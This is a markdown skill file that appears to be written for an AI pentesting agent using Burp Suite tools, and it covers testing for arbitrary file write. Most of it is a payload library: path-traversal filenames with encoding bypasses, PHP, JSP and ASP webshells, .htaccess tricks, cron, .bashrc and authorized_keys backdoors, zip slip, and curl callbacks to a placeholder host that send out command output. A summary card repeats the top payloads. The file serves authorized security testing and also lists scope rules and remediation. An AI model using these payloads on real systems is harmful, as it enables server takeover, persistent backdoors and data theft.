---
skill: arbitrary-file-write
name: Arbitrary File Write Testing
version: 1.0.0
category: file
severity: critical
owasp: [A01:2021, A03:2021]
cwe: [CWE-22, CWE-23, CWE-73]
tags: [vapt, file, write, traversal, rce]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints_with_write, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Arbitrary File Write

## Purpose
Detect arbitrary file write — writing attacker-controlled content to
any path on the server (outside intended upload dir). RCE via cron,
SSH keys, webshells, `authorized_keys`, `~/.bashrc`, etc.

## When to Use
- Upload endpoint with path traversal in filename.
- Export / save / create endpoints with path param.
- Log file writing with user-controlled content.
- Any endpoint that writes files based on user input.
- Zip slip → arbitrary write via extraction.

## Preconditions & Signals
- Upload accepts filename with path (`filename="../../x"`).
- Endpoint saves to user-supplied path.
- Endpoint writes logs / cache / config to user-controlled path.
- App user has write permissions to sensitive dirs.
- Zip extract without sanitisation (cross-ref `86`).

## Agent Workflow
1. **Identify write surfaces** — via `get_proxy_history` +
   `get_sitemap`. Look for:
   - Upload endpoints (`multipart/form-data`, `file=`).
   - Export endpoints (`?export=`, `?save=`, `?path=`).
   - Config / settings save.
   - Log / audit write.
   - Cache file write.
   - Backup / restore.
2. **Test filename path injection**:
   - Upload a file with `filename="../../test.txt"`.
   - Verify write by reading `/var/www/../test.txt` or listing.
3. **Test content injection**:
   - Write PHP shell to webroot.
   - Write SSH `authorized_keys`.
   - Write cron job.
   - Write `.htaccess` (executes uploaded `.jpg` as PHP).
   - Write `/etc/cron.d/evil` (if root).
4. **Test path in body / query / header**:
   - `{"path":"/tmp/test.txt","content":"hello"}`
   - `?path=../../test.txt&content=hello`
   - `X-File-Path: ../../test.txt`
5. **Test encoding bypasses** — see `80` traversal payloads.
6. **Test absolute path** — `filename="/tmp/test.txt"`.
7. **Verify write** — read back the file (via traversal, or via
   reading the intended location).
8. **Escalate**:
   - **Webshell** — write `.php` to webroot.
   - **SSH key** — write `~/.ssh/authorized_keys` (app user).
   - **Cron** — write `/etc/cron.d/evil` (needs root).
   - **`authorized_keys`** — write to `/home/<user>/.ssh/authorized_keys`.
   - **`~/.bashrc`** — command executes on next shell.
   - **`.htaccess`** — Apache executes `.jpg` as PHP.
   - **`/etc/ld.so.preload`** — LD_PRELOAD (needs root).
9. **Confirm RCE** — execute `id`, capture output.
10. **Evidence** — request, write confirmation, RCE output.

## Payload Library

**Filename path injection**
```
filename="../../test.txt"
filename="../test.txt"
filename="/tmp/test.txt"
filename="....//....//test.txt"
filename="..%2f..%2ftest.txt"
filename="%2e%2e%2f%2e%2e%2ftest.txt"
filename="..%c0%af..%c0%aftest.txt"
filename="..\test.txt"
filename="..\\..\\test.txt"
```

**Body / query / header path**
```json
{"filename":"../../test.txt","content":"hello"}
{"path":"../../test.txt","content":"hello"}
{"file":"../../test.txt","data":"hello"}
```
```
?path=../../test.txt&content=hello
?filename=../../test.txt&content=hello
```

```http
X-File-Path: ../../test.txt
X-File-Name: ../../test.txt
X-Upload-Path: ../../test.txt
```

**Webshell write — PHP**
```
filename="../../var/www/html/shell.php"
Content: <?php system($_GET['c']); ?>
```

**Webshell write — JSP**
```
filename="../../webapps/ROOT/shell.jsp"
Content: <%= Runtime.getRuntime().exec(request.getParameter("c")) %>
```

**Webshell write — ASP**
```
filename="../../inetpub/wwwroot/shell.asp"
Content: <% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("c")).StdOut.ReadAll) %>
```

**`.htaccess` write (Apache — executes `.jpg` as PHP)**
```
filename="../../var/www/html/.htaccess"
Content:
  AddType application/x-httpd-php .jpg
  php_flag engine on
```
Then upload `shell.jpg` with PHP body → accessed → executed.

**`.user.ini` write (PHP-FPM)**
```
filename="../../var/www/html/.user.ini"
Content:
  auto_prepend_file=evil.jpg
```

**SSH `authorized_keys`**
```
filename="/home/<user>/.ssh/authorized_keys"
Content: ssh-rsa AAAA...attacker key...
```
(Requires app user home writable and `.ssh` exists.)

**SSH `.bashrc`**
```
filename="/home/<user>/.bashrc"
Content: curl http://COLLAB/$(id) &
```
(Next shell access as user → callback.)

**Cron job (requires root or cron-enabled user)**
```
filename="/etc/cron.d/evil"
Content: * * * * * root curl http://COLLAB/$(id)
```

**Crontab (user)**
```
filename="/var/spool/cron/crontabs/<user>"
Content: * * * * * curl http://COLLAB/$(id)
```

**`/etc/ld.so.preload`**
```
filename="/etc/ld.so.preload"
Content: /tmp/evil.so
```
(Requires root + preloaded `.so`.)

**`/root/.ssh/authorized_keys`**
```
filename="/root/.ssh/authorized_keys"
Content: ssh-rsa AAAA...attacker
```
(Requires app user = root.)

**Webshell via path + filename**
```
Content-Disposition: form-data; name="file"; filename="../../var/www/html/shell.php"
Content-Type: image/jpeg

<?php system($_GET['c']); ?>
```

**Write via `Content-Disposition` filename only**
```
filename="../../var/www/html/shell.php"
Content: (any)
```
(File written to path; extension may differ — try without extension
and rely on `.htaccess` to execute.)

**Config injection (log4j, Spring config, etc.)**
```
filename="../../config/application.properties"
Content: spring.datasource.url=jdbc:mysql://COLLAB:3306/x
```
(OOB callback from app.)

**`/etc/passwd` write (if root)**
```
filename="/etc/passwd"
Content: root2::0:0:root:/root:/bin/bash
```
(Adds a user — do NOT do this in production; report only if
vulnerable but do not persist.)

**Path to write proof — temp file**
```
filename="/tmp/pwn.txt"
Content: WRITE_PROOF_<random>
```
Then read via traversal (`80`) to verify.

**Zip slip — arbitrary write via archive extraction (cross-ref `86`)**
```
Create zip with entry:
  ../../var/www/html/shell.php  (content = PHP shell)
Upload → server extracts → shell written to webroot.
```

**Write via export — CSV / XLSX to arbitrary path**
```
GET /export?format=csv&path=../../var/www/html/evil.csv
```

**Write via cache / log path**
```
GET /log?file=../../var/www/html/evil.php&content=<?php system('id'); ?>
```

**Write + symlink (advanced)**
```
1. Upload symlink: `link` → `/etc/passwd`.
2. Access upload with `link` — follows symlink to write to `/etc/passwd`.
```
(Requires upload to preserve symlink — via zip.)

**Write via `php://filter` chain (rare)**
```
?page=php://filter/convert.base64-decode/resource=shell.php
```
(Decodes base64 into target file — `write=convert.base64-decode`.)

**Write via FTP / SFTP if supported**
```
(Send to ftp://target/evil.php via include param)
```

**Write via Java `FileOutputStream` via deserialization**
```
(Cross-ref 41-code-injection + 86-zip-slip)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Temp file written + readable | Arbitrary write confirmed |
| Webshell in webroot → executed | RCE confirmed |
| `.htaccess` written → `.jpg` executes | RCE confirmed |
| `authorized_keys` written → SSH works | RCE confirmed |
| Cron written → callback received | RCE confirmed (delayed) |
| OOB callback from `~/.bashrc` | Confirmed on next login |
| Shell executes `id` | RCE confirmed |

## False Positives
- File written but outside reach (temp dir cleared).
- File written to a directory but with wrong permissions (not
  executable).
- File written with different content (sanitisation).
- File written but path normalised (can't escape).
- WAF blocks.
- Webshell written but PHP disabled in upload dir.

## Burp MCP Hooks
- `set_active_editor_contents` for multipart bodies with traversal
  filenames.
- `send_http1_request` for each probe.
- `send_burp_collaborator` for OOB write confirmation (write a file
  that triggers callback when executed by cron / bashrc / next
  request).
- `get_burp_collaborator_interactions` to confirm.
- `get_proxy_history` to verify follow-up reads.

## Reporting
Endpoint, path traversal technique, write target, content, proof
(read-back or execution), impact (RCE), CVSS (critical).

## Remediation
- Sanitise filename — strip `/`, `\`, `..`, null bytes.
- Rename files with UUID + safe extension.
- Store uploads outside webroot.
- Validate filename with strict regex.
- Resolve path against base dir; verify containment.
- Use file IDs, not paths.
- Disable upload directory execution (`.htaccess` `AllowOverride None`,
  `php_flag engine off`).
- Run as non-root.
- Restrict app user's filesystem permissions (`chmod`, `setfacl`).
- AppArmor / SELinux.
- Validate archive entries on extract (cross-ref `86`).
- Patch Zip Slip (cross-ref `86`).
- Do not write to world-writable dirs.
- Log file writes.

## Safety & Rules
- Authorized scope only.
- Use test account.
- **Never write to `/etc/passwd`, `/etc/shadow`, `/etc/cron.d/` on
  real servers** — these have system-wide impact.
- **Do not** write SSH `authorized_keys` on real servers without
  explicit written permission — you're creating a backdoor.
- **Do not** persist webshells; clean up immediately.
- Use temp files (`/tmp/test.txt`) with unique markers.
- Verify write via read-back, not execution, when possible.
- If RCE proof is needed, use `id` output only.
- Log every request.
- **Document any persistent write** in the report.

## References
- OWASP: "Path Traversal"
- CWE-22 / CWE-23 / CWE-73
- PortSwigger: "Path traversal"
- "Arbitrary File Write to RCE" research (HackerOne disclosures)

## Card

```markdown
---
skill: arbitrary-file-write
card: true
full: full/84-arbitrary-file-write.md
severity: critical
---
# Arbitrary File Write — Card

## Purpose
Write files to any path on server — RCE via webshell / cron / keys.

## Load when
- Upload accepts filename with path (`filename="../../x"`)
- Export / save / log endpoints accept path
- Zip slip confirmed

## Signals
- `filename` field accepts `/`, `..`
- Temp file read-back confirms write
- `.htaccess` accepted → `.jpg` executes

## Top payloads
| Goal | Payload |
|---|---|
| Temp file write | `filename="../../tmp/test.txt"` |
| Webshell | `filename="../../var/www/html/shell.php"` + PHP body |
| `.htaccess` | `filename="../../var/www/html/.htaccess"` + `AddType application/x-httpd-php .jpg` |
| SSH key | `filename="/home/user/.ssh/authorized_keys"` + attacker key |
| Cron (root) | `filename="/etc/cron.d/evil"` + `* * * * * root curl COLLAB` |
| `.bashrc` | `filename="/home/user/.bashrc"` + `curl COLLAB` |

## MCP tools
`set_active_editor_contents` (multipart), `send_http1_request`,
`send_burp_collaborator` (OOB execution confirm).

## Confirmed when
- Temp file read-back → confirmed
- Webshell executes `id` → RCE confirmed
- OOB callback from cron / bashrc → RCE confirmed (delayed)

## Load full skill for
- Full write-target catalogue
- Encoding bypasses
- Post-write exploitation chains

## Cross-refs
- Traversal → `80` · LFI → `81`
- Zip slip → `86` · Upload → `75`/`76`
- Code injection → `41`
```